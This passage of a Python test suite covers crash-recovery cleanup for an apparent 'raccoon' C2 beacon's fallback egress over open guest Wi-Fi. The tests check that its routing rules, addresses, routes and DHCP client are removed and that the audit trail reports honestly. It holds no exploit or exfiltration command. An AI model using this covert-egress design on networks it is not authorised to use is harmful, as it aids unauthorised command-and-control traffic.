        # `route_left: ''` saying the opposite.
        #
        # `docs/WAY_OUT.md` says the trail is what you read to decide
        # whether the box is clean, and treats a spurious
        # `rolled: false` as the harm the give-up counter exists to
        # prevent. This is the ordinary path: a SIGKILL or a power cut
        # on a box whose radio also carries an operator address, which
        # is what keeps the kernel from dropping the route with the
        # rung's last address.
        #
        # Every other sweep test asserts `assertFalse(rolled)`, and the
        # one asserting True has no operator address -- so the fixture's
        # kernel deletes the route with the last address and `rolled`
        # arrives true for a different reason.
        self.kernel_table_routes.append("default via 192.168.9.254 "
                                        "dev wlan0")
        self.kernel_table_used = True
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # An operator's own address on the radio, so the kernel keeps
        # the route when this rung's address goes.
        self.kernel_addresses["192.168.9.7"] = 24

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted)
        restarted._way_out_sweep_radio()

        swept = [line for line in self.trail(restarted)
                 if line.get("event") == "sweep"]
        self.assertTrue(swept, "the sweep wrote no trail line")
        line = swept[-1]
        self.assertEqual(
            self.kernel_table_routes, ["default via 192.168.9.254 dev wlan0"],
            "the operator's route is not back: %r"
            % (self.kernel_table_routes,))
        self.assertEqual(self.kernel_rules, [])
        self.assertEqual(line.get("route_left"), "",
                         "the audit found a route of this rung's left")
        self.assertTrue(
            line.get("rolled"),
            "the trail says the box is not clean about a box whose table, "
            "rules and addresses are all the operator's: %r" % (line,))
        self.assertNotIn(
            "not** clean", line.get("outcome", ""),
            "the sentence still quotes a route the replay removed: %r"
            % (line.get("outcome"),))

    def test_a_sweep_that_did_not_finish_keeps_its_own_sentence(self):
        # The other direction of both guards. A sweep whose `ip rule
        # del` the kernel refuses did **not** finish, so `rolled` must
        # stay false and the rollback's own sentence -- which names
        # what is left -- must not be replaced by the replay's
        # reassurance. Widening either guard to always fire is
        # invisible without this case.
        self.kernel_table_routes.append("default via 192.168.9.254 "
                                        "dev wlan0")
        self.kernel_table_used = True
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.kernel_addresses["192.168.9.7"] = 24

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted, fail_at="ip rule del")
        restarted._way_out_sweep_radio()

        swept = [line for line in self.trail(restarted)
                 if line.get("event") == "sweep"]
        self.assertTrue(swept)
        line = swept[-1]
        self.assertFalse(
            line.get("rolled"),
            "a sweep that could not delete its own rule says the box is "
            "clean: %r" % (line,))
        # The refused `ip rule del` leaves the **address** behind in
        # this fixture's kernel, and the sentence names it -- which is
        # what must survive: the replay's reassurance replaces only the
        # clause about the table.
        self.assertIn(
            "192.168.9.42", line.get("outcome", ""),
            "the sentence no longer names what is left: %r"
            % (line.get("outcome"),))

    def test_a_crashed_process_leaves_the_rung_up_and_the_next_one_sweeps(
            self):
        # `Beacon.stop()` rolls the rung back because the bind that makes
        # it useful dies with the process -- and a process that is
        # **killed** never reaches it. `raccoon-beacon.service` is
        # `Restart=always`, so a SIGKILL after `TimeoutStopSec`, an OOM
        # kill or a power cut leaves the association, the lease, a
        # renewing `dhclient`, the address, the rule and the route
        # behind; the next process holds no bind, so `stop()` sees
        # nothing to undo and the radio stays up for the rest of the
        # deployment. Measured on a real kernel.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertTrue(self.kernel_rules)
        self.assertTrue(self.kernel_addresses)

        # The process is killed: nothing runs, and a fresh one starts on
        # the same device with the same files.
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        self.assertEqual(restarted._way_out_source, "",
                         "a fresh process has no bind, which is the whole "
                         "reason the rung has to be swept")

        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(self.kernel_rules, [],
                         "the dead process's source rule was left: %r"
                         % (self.kernel_rules,))
        self.assertEqual(self.kernel_addresses, {},
                         "the dead process's address was left on the radio")
        # **And the route goes without a route command.** The sweep
        # deletes none: the install refuses to claim a route it found
        # already in the table because an operator may hold the same
        # words, and a sweep reconstructing one from the lease deletes
        # exactly that route one process later with nothing recording
        # whose it was -- measured on a real kernel, an operator's
        # default gone from table 100 and their own rule then selecting
        # an empty table. The kernel settles it: deleting the address a
        # gateway was reachable through takes the route with it.
        self.assertEqual([c for c in joined if "route del" in c], [],
                         "the sweep deleted a route it cannot prove is its "
                         "own: %r" % (joined,))
        self.assertEqual(self.kernel_table_routes, [],
                         "the scoped route was left in the table: %r"
                         % (self.kernel_table_routes,))
        self.assertTrue(
            [c for c in joined if c.startswith("dhclient -r")],
            "the renewing client was left on the guest SSID: %r" % (joined,))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertTrue(swept["rolled"])
        self.assertEqual(swept["route_left"], "",
                         "the trail says a route was left when none was")

    def test_a_route_the_sweep_leaves_is_named_rather_than_deleted(self):
        # The case where the kernel does *not* clean up after the
        # address: another address on the same device keeps the gateway
        # reachable, measured -- and that is exactly the case where the
        # route may be an operator's, because an operator holding a
        # route via that gateway holds an address in its subnet. So the
        # sweep leaves it and names it, in the log and on the trail,
        # rather than deleting an operator's route in silence.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.kernel_addresses["192.168.9.7"] = 24       # an operator's
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route del" in c], [])
        self.assertEqual(self.kernel_table_routes,
                         ["default via 192.168.9.1 dev wlan0"])
        self.assertEqual(self.kernel_addresses, {"192.168.9.7": 24},
                         "the operator's own address was taken: %r"
                         % (self.kernel_addresses,))
        said = "\n".join(logs.output)
        self.assertIn("still holds", said,
                      "the route left behind was not named: %r" % said)
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertEqual(swept["route_left"],
                         "default via 192.168.9.1 dev wlan0")

    def test_the_sweep_will_not_act_when_the_mark_and_the_radio_disagree(self):
        # `_radio_iface()` was asked first, so the device the mark names
        # was only ever consulted when no radio was discoverable at all.
        # On a host where the marked address had moved -- a USB
        # re-enumeration, a rename, an operator moving it -- this
        # released a lease and ran `iw dev <radio> disconnect` against
        # an association an operator established, left the address where
        # it actually was, and reported the interface clean. At every
        # beacon start.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        with mock.patch.object(restarted, "_radio_devices_of",
                               lambda addresses: {address: "eth7"
                                                  for address in addresses}):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(
            [c for c in joined
             if c.startswith(("iw ", "dhclient", "ip addr del",
                              "ip rule del", "ip link set"))], [],
            "the sweep acted while the mark and the radio disagreed: %r"
            % (joined,))
        said = "\n".join(logs.output)
        self.assertIn("will not act", said)
        self.assertIn("192.168.9.42 on eth7", said,
                      "the message does not say which address is where: %r"
                      % said)
        self.assertIn("radio is wlan0", said)
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"])

    def test_a_rule_naming_an_address_nobody_holds_costs_only_the_rule(self):
        # A lease that expired, or an address something else removed:
        # the rollback would have run `iw dev <radio> disconnect` for
        # residue that is not there, which drops an association an
        # operator may have established.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.kernel_addresses.clear()       # the address is gone, the rule is not
        self.assertTrue(self.kernel_rules)

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        with self.assertLogs("raccoon.c2", level="WARNING"):
            restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(self.kernel_rules, [],
                         "the stale rule was left: %r" % (self.kernel_rules,))
        # **And this rung's own client**, which needs no address to be
        # running: the first form of this branch said "the rule is all
        # there was to remove" and left a `dhclient` renewing on the
        # guest SSID for the life of the device -- measured, pid alive
        # and the lease unexpired. That is the residue this rung's own
        # rollback spends a paragraph on.
        self.assertTrue([c for c in joined if c.startswith("dhclient -r")],
                        "a client renewing on the guest SSID was left: %r"
                        % (joined,))
        # The association is a different matter and is left: `iw
        # disconnect` against a radio this rung may not be on is not
        # its to run, and the log says so.
        self.assertEqual([c for c in joined if c.startswith("iw ")], [],
                         "the sweep disassociated a radio it cannot claim "
                         "to be on: %r" % (joined,))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        # **False, because this rung's own route is still in the
        # table**: the branch did everything it could and the audit
        # names what is left, which is what `rolled` is for. Every
        # branch used to answer this question for itself; one place
        # answers it now, from the audit.
        self.assertFalse(swept["rolled"])
        self.assertEqual(swept["route_left"],
                         "default via 192.168.9.1 dev wlan0")

    def test_a_table_nobody_could_read_is_not_a_table_with_nothing_in_it(
            self):
        # `route_left` answered `""` for a reading it never took: it
        # took an interface as a guard, and on a host with no
        # discoverable radio it returned early -- so the one field an
        # operator reads said "the table is clean" about a table nobody
        # looked in. The reading is device-blind, so the guard bought
        # nothing. `None` is "not asked", which is the distinction every
        # other reader in this rung carries.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted, fail_at="ip route show table")
        restarted._way_out_sweep_radio()

        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertIsNone(swept["route_left"],
                          "a table that could not be read was reported as "
                          "a table with nothing in it: %r" % (swept,))
        # **And the verdict follows.** `None` governed the retirement --
        # rightly, a record is not dropped on a reading nobody took --
        # and not `rolled`, so a sweep that could not read the table it
        # writes to still said `true` in the one field an operator reads
        # as "the box is clean".
        self.assertFalse(swept["rolled"],
                         "a sweep that could not read its own table said "
                         "it finished: %r" % (swept,))

    def test_a_refusing_sweep_still_says_what_is_in_the_table(self):
        # The two branches that refuse to act wrote a trail line and
        # asked the table nothing, so an operator's genuinely displaced
        # route stayed displaced with `route_left: ""` beside it. The
        # audit is not the replay: refusing to touch a device is not a
        # reason to stop reading this rung's own table.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.kernel_addresses["10.88.0.5"] = 24
        # And a route of theirs for the install to displace, so the
        # record this sweep must **not** spend actually holds one.
        theirs = "default via 10.88.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs)

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        with mock.patch.object(restarted, "_radio_devices_of",
                               lambda addresses: {address: "eth7"
                                                  for address in addresses}):
            restarted._way_out_sweep_radio()

        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertEqual(swept["route_left"],
                         "default via 192.168.9.1 dev wlan0",
                         "a sweep that refused to act said nothing about "
                         "the table: %r" % (swept,))
        self.assertFalse(swept["rolled"])
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "a sweep that refused to touch the device still "
                         "replayed a record: %r" % (joined,))
        # And the record is **still there** afterwards, because the
        # refusal is not a reason to spend a try on it: the replay is
        # for the branches that acted.
        record = restarted._radio_ledger()
        self.assertIsNotNone(
            record, "a sweep that refused to act consumed the record anyway")
        self.assertEqual(record["displaced"], theirs,
                         "the operator's displaced route was dropped from "
                         "the record by a sweep that touched nothing: %r"
                         % (record,))

    def test_a_record_a_stranger_could_have_written_is_still_bounded(self):
        # The try counter is a number out of a file. A directory this
        # euid owns is the guard on *provenance*, not on contents -- and
        # `isinstance(True, int)` is True, a JSON integer has no bound,
        # and a negative or enormous count would either spend the record
        # at once or keep it for ever. Anything that is not a small
        # positive count starts again at one.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        for count in (True, -1, 0, 10 ** 400, 2.5, "3", None, 99):
            with self.subTest(count=repr(count)):
                beacon._way_out_write(
                    "way_out_radio.route",
                    {"version": 2,
                     "installed": "default via 1.2.3.4 dev wlan0",
                     "displaced": "default via 10.77.0.1 dev wlan0",
                     "tries": count})
                self.radio(beacon, fail_at="ip route replace")
                beacon._radio_replay_ledger(True)
                record = beacon._radio_ledger()
                self.assertIsNotNone(
                    record,
                    "a count of %r spent the record on one failure"
                    % (count,))
                self.assertEqual(record["tries"], 1,
                                 "a count of %r was carried through: %r"
                                 % (count, record))

    def test_a_sweep_with_no_radio_did_not_end_the_client_either(self):
        # `not radio` read as "nothing to do" in that branch's verdict,
        # so a sweep that could not name a device said it finished while
        # an orphaned `dhclient` -- the residue this feature's own page
        # builds its detection argument on -- went unsignalled. The pid
        # is in `_WAY_OUT_RADIO_PID` for whoever reads the log.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.kernel_addresses.clear()        # the lease expired
        self.kernel_table_routes[:] = []
        self.assertTrue(self.kernel_rules)

        restarted = self.beacon(tap=self.open_ssid())
        ran = self.radio(restarted)
        with mock.patch.object(restarted, "_radio_iface",
                               lambda: (None, "no wireless interface")):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                restarted._way_out_sweep_radio()

        self.assertEqual(self.kernel_rules, [],
                         "the mark was left behind")
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if c.startswith("dhclient")], [],
                         "a client was released on a device this sweep "
                         "cannot name: %r" % (joined,))
        self.assertIn("was not ended", "\n".join(logs.output))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"],
                         "a sweep that ended no client said it finished: %r"
                         % (swept,))

    def test_a_client_the_sweep_could_not_end_is_not_a_clean_sweep(self):
        # That branch logged "the rule and this rung's own DHCP client
        # was all there was to remove" without reading the status, so an
        # orphaned client renewing on a guest SSID -- the residue this
        # rung's own page builds its detection argument on -- was
        # reported as removed on a device where `dhclient` is not on the
        # PATH. Which is the failure the PATH class in
        # `test_way_out_handoff` exists for.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # The lease expired, so the kernel dropped the address and
        # every route through the device with it -- which leaves the
        # rule as the only mark, and the table with nothing in it, so
        # the verdict here is about the client and nothing else.
        self.kernel_addresses.clear()
        self.kernel_table_routes[:] = []
        self.assertTrue(self.kernel_rules)

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted, fail_at="dhclient")
        with self.assertLogs("raccoon.c2", level="WARNING"):
            restarted._way_out_sweep_radio()

        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"],
                         "a client this sweep could not end was reported as "
                         "removed: %r" % (swept,))

    def test_a_branch_that_runs_no_rollback_still_asks_the_table(self):
        # The sweep's own `None` check, isolated: the rule-only branch
        # calls no rollback, so its verdict is its own -- and with the
        # table unreadable it answered `rolled: true` over a reading
        # nobody took. The teardown's verdict covers the branch that
        # *does* roll back, which is why this needs the other one.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.kernel_addresses.clear()        # the lease expired
        self.kernel_table_routes[:] = []
        self.assertTrue(self.kernel_rules)

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted, fail_at="ip route show table")
        with self.assertLogs("raccoon.c2", level="WARNING"):
            restarted._way_out_sweep_radio()

        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertEqual(self.kernel_rules, [],
                         "this test needs the rule to have been removed")
        self.assertIsNone(swept["route_left"])
        self.assertFalse(swept["rolled"],
                         "a branch that ran no rollback said it finished "
                         "over a table it could not read: %r" % (swept,))

    def test_every_leg_of_a_multipath_record_has_to_still_exist(self):
        # `parts.index("dev")` finds the **first** leg, so the existence
        # check asked about one device and then handed the kernel a spec
        # naming another that is gone -- which `ip route replace`
        # refuses whole, so the record spent three starts on a replay
        # that could never work.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        mine = beacon._radio_ledger()["installed"]
        beacon._way_out_write(
            "way_out_radio.route",
            {"version": 2, "installed": mine,
             "displaced": ("default nexthop via 10.0.0.1 dev wlan0 weight 1 "
                           "nexthop via 10.0.0.2 dev gone0 weight 1")})
        # This rung's own route still in the table, so the retirement
        # does not fire for another reason.
        self.kernel_table_routes[:] = [mine]
        self.kernel_addresses["10.88.0.1"] = 24

        root = os.path.join(self.root, "sysfs-legs")
        os.makedirs(os.path.join(root, "wlan0"), exist_ok=True)
        ran = self.radio(beacon)
        with mock.patch.object(beacon_mod, "_RADIO_SYSFS", root):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                beacon._radio_replay_ledger(True)

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "a spec naming a device that is gone was handed to "
                         "the kernel: %r" % (joined,))
        said = "\n".join(logs.output)
        self.assertIn("gone0", said,
                      "the leg that is missing is not named: %r" % said)
        self.assertNotIn("wlan0 does not exist", said)
        record = beacon._radio_ledger()
        self.assertEqual(record["displaced"], "")
        self.assertEqual(record["installed"], mine)

    def test_the_sweep_will_not_act_on_a_mark_it_cannot_place(self):
        # `""` meant both "no device holds it" and "the kernel could not
        # be asked", and the second answer routed into the branch that
        # deletes the rule -- the only record anywhere that this rung
        # was ever up -- leaving the address, the lease, the client and
        # the association. Measured on a real kernel. Every later sweep
        # then finds nothing at all, which is worse than not sweeping.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted, fail_at="ip -o addr show")
        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        # It may still *read* -- the audit of this rung's own table runs
        # even where the sweep refuses to touch the device, because a
        # trail line saying `route_left: ""` about a table nobody looked
        # in reads as "the table is clean".
        self.assertEqual(
            [c for c in joined
             if not c.startswith(("ip rule show", "ip -o addr show",
                                  "ip route show"))], [],
            "the sweep acted on a mark it could not place: %r" % (joined,))
        self.assertTrue(self.kernel_rules,
                        "the only record that the rung was up was deleted")
        self.assertIn("could not be asked which device",
                      "\n".join(logs.output))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"])

    def test_the_device_reading_is_per_address_against_a_real_reader(self):
        # The stray-mark test below replaces `_radio_devices_of`, so it
        # pins the branch and nothing about the reader. Driven here: two
        # marks, one on the radio and one elsewhere, and the sentence
        # has to pair each address with its **own** device -- a reader
        # that answered with the first device it found for every address
        # printed one device twice, which is a by-hand instruction that
        # deletes the wrong thing on the wrong interface.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        self.kernel_rules.append(("10.9.9.9", "100", "29999"))
        self.kernel_elsewhere["10.9.9.9"] = "eth0"

        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            restarted._way_out_sweep_radio()

        said = "\n".join(logs.output)
        self.assertIn("192.168.9.42 on wlan0", said,
                      "the reader did not place the radio's own mark: %r"
                      % said)
        self.assertIn("10.9.9.9 on eth0", said,
                      "the reader answered with one device for both "
                      "addresses: %r" % said)
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(
            [c for c in joined
             if c.startswith(("iw ", "dhclient", "ip addr del",
                              "ip rule del"))], [], joined)

    def test_marks_on_two_devices_refuse_even_with_no_radio_in_sight(self):
        # The other half of that guard, and the half a single-device
        # fixture cannot reach: with no radio discoverable there is no
        # name to compare against, so "they are not all on the radio"
        # cannot fire -- and two devices is still a state this sweep
        # cannot undo honestly.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        self.kernel_rules.append(("10.9.9.9", "100", "29999"))
        self.kernel_elsewhere["10.9.9.9"] = "eth0"

        with mock.patch.object(restarted, "_radio_iface",
                               lambda: (None, "no wireless interface")):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                restarted._way_out_sweep_radio()

        self.assertIn("more than one device", "\n".join(logs.output))
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(
            [c for c in joined
             if c.startswith(("iw ", "dhclient", "ip addr del",
                              "ip rule del"))], [], joined)
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"])

    def test_one_stray_mark_does_not_disable_the_whole_sweep_silently(self):
        # The reading was "where is the *first* marked address", and the
        # refusal it fed was for the whole list -- so one stray mark
        # left a live rung whole, and the by-hand instruction paired
        # that first address with another address's device: a command
        # that deletes the wrong thing on the wrong interface.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        self.kernel_rules.append(("10.9.9.9", "100", "29999"))
        with mock.patch.object(
                restarted, "_radio_devices_of",
                lambda addresses: {"192.168.9.42": "wlan0",
                                   "10.9.9.9": "lo"}):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                restarted._way_out_sweep_radio()

        said = "\n".join(logs.output)
        self.assertIn("192.168.9.42 on wlan0", said,
                      "the message does not pair each address with its own "
                      "device: %r" % said)
        self.assertIn("10.9.9.9 on lo", said)
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(
            [c for c in joined
             if c.startswith(("iw ", "dhclient", "ip addr del",
                              "ip rule del"))], [],
            "the sweep acted while a mark was somewhere it cannot be: %r"
            % (joined,))

    def test_the_route_the_install_displaced_outlives_the_process(self):
        # The ledger lived in this process's memory, and this process is
        # what dies: measured on a real kernel, a SIGKILL left an
        # operator's own `default via 10.77.0.1 dev wlan0 table 100`
        # permanently replaced by the guest gateway, their own rule at
        # another priority still selecting it, their traffic leaving by
        # the guest SSID, and nothing in any log or on the trail saying
        # a route had been displaced at all. A comment two screens up
        # claimed "the sweep at startup is what cleans that up"; it
        # could not, because it had no record to clean up from.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertNotIn(theirs, self.kernel_table_routes,
                         "this test needs the install to have displaced it")

        # Killed: nothing runs. The next process reads the file.
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "the operator's route was not put back: %r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)
        # And the file goes with it, so the next sweep does not replay a
        # route somebody has since changed.
        self.assertFalse(
            os.path.exists(os.path.join(restarted._way_out_state_dir,
                                        "way_out_radio.route")),
            "the ledger file outlived the route it records")
        # **And the route it just restored is not then reported as
        # residue.** The trail would otherwise say "table 100 still
        # holds <that route>" two lines after saying it put it back,
        # which is the opposite claim about the same route.
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertEqual(swept["route_left"], "",
                         "the route the sweep restored was reported as "
                         "something left behind: %r" % (swept,))

    def test_a_repeat_at_another_gateway_does_not_record_its_own_route(self):
        # `already` catches a route worded **identically** to the one
        # about to be installed, and a repeat whose lease names a
        # different gateway -- a second AP on the SSID, a DHCP
        # reconfiguration, another open SSID -- displaces attempt 1's
        # own default. Recording that overwrote both ledgers with the
        # rung's own route, so the operator's was lost from each and the
        # sweep then replayed a route the kernel refuses: measured on a
        # real kernel, `Nexthop has invalid gateway`, table 100 left
        # empty, and the operator's policy-routed traffic black-holed.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs)

        # The second attempt's lease names another gateway.
        self.radio(beacon, lease=self.a_lease(router="192.168.9.254"))
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        self.assertEqual(beacon._radio_displaced, theirs,
                         "the repeat recorded this rung's own route as an "
                         "operator's: %r" % (beacon._radio_displaced,))
        ledger = os.path.join(beacon._way_out_state_dir,
                              "way_out_radio.route")
        with open(ledger, "r") as handle:
            record = json.loads(handle.read())
        self.assertEqual(record["displaced"], theirs,
                         "the durable record holds this rung's own route, "
                         "so the operator's is lost from both")
        self.assertEqual(record["installed"],
                         "default via 192.168.9.254 dev wlan0",
                         "the record does not say what this rung put "
                         "there, which is how a later process tells its "
                         "own route from an operator's: %r" % (record,))

        beacon.stop()

        self.assertIn(theirs, self.kernel_table_routes,
                      "the operator's route was not put back: %r"
                      % (self.kernel_table_routes,))

    def test_a_second_process_knows_its_own_rungs_route(self):
        # The discriminator was `displaced == self._radio_route`, which
        # is this process's memory -- empty in a fresh one, by design,
        # and a fresh one is exactly what the file on disk exists for.
        # A killed process leaves its own route in the table whenever
        # something else keeps the device's addresses alive (an
        # operator's management address on the radio, which this rung
        # cites as its reason for existing), and the next process's
        # install then read that route as an operator's. Measured end to
        # end on a real kernel: a later sweep replayed it, installing an
        # **open guest network's gateway** as a default inside the
        # operator's own policy table, deleted the record, and wrote a
        # clean line on the trail.
        first = self.beacon(tap=self.open_ssid())
        self.onboard(first)
        self.radio(first)
        self.assertNotIn("[error]", first._exec_egress("radio"))
        mine = "default via 192.168.9.1 dev wlan0"
        self.assertIn(mine, self.kernel_table_routes)
        # The operator's own address, which is what keeps this rung's
        # route alive through the sweep: the kernel drops a device's
        # routes only when its last address goes.
        self.kernel_addresses["10.88.0.5"] = 24

        second = self.beacon(tap=self.open_ssid())
        self.onboard(second)
        self.radio(second)
        second._way_out_sweep_radio()
        self.assertEqual(self.kernel_table_routes, [mine],
                         "this test needs the dead process's route to "
                         "survive the sweep: %r" % (self.kernel_table_routes,))

        # And now the second process climbs the rung, on a lease that
        # names another gateway.
        self.radio(second, lease=self.a_lease(router="192.168.9.254"))
        self.assertNotIn("[error]", second._exec_egress("radio"))

        with open(os.path.join(second._way_out_state_dir,
                               "way_out_radio.route"), "r") as handle:
            record = json.loads(handle.read())
        self.assertEqual(record["displaced"], "",
                         "a second process recorded this rung's own route "
                         "as an operator's: %r" % (record,))
        self.assertEqual(record["installed"],
                         "default via 192.168.9.254 dev wlan0")

        # So the sweep that follows puts nothing back, rather than
        # installing a guest gateway's default into table 100.
        third = self.beacon(tap=self.open_ssid())
        self.onboard(third)
        ran = self.radio(third)
        third._way_out_sweep_radio()
        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "the sweep installed a route of this rung's own "
                         "as an operator's: %r" % (joined,))

    def test_nothing_is_recorded_when_the_install_itself_failed(self):
        # The record was written **before** the `ip route replace` it
        # records, and an open network can make that fail by handing an
        # off-subnet router -- attacker-controlled on a guest SSID. The
        # file then outlived a displacement that never happened, and the
        # next start's sweep replayed that spec over whatever the
        # operator had in table 100 by then, logging that it had
        # restored a route it displaced.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        # And the address that route needs to outlive the rollback: the
        # kernel drops a device's routes when its last address goes.
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon, fail_at="ip route replace")

        self.assertIn("[error]", beacon._exec_egress("radio"))

        self.assertFalse(
            os.path.exists(os.path.join(beacon._way_out_state_dir,
                                        "way_out_radio.route")),
            "a displacement that never happened is on the record")
        self.assertIn(theirs, self.kernel_table_routes,
                      "this test needs the operator's route untouched")

    def test_the_rollbacks_replay_will_not_take_a_route_it_does_not_know(
            self):
        # The sweep's replay was given this precondition and the
        # rollback's was not: the same act, two callers, one fix.
        # Measured on a real kernel -- an operator's *newer* default,
        # put in table 100 while the rung was up, overwritten on
        # teardown by the route from before it, the record deleted, and
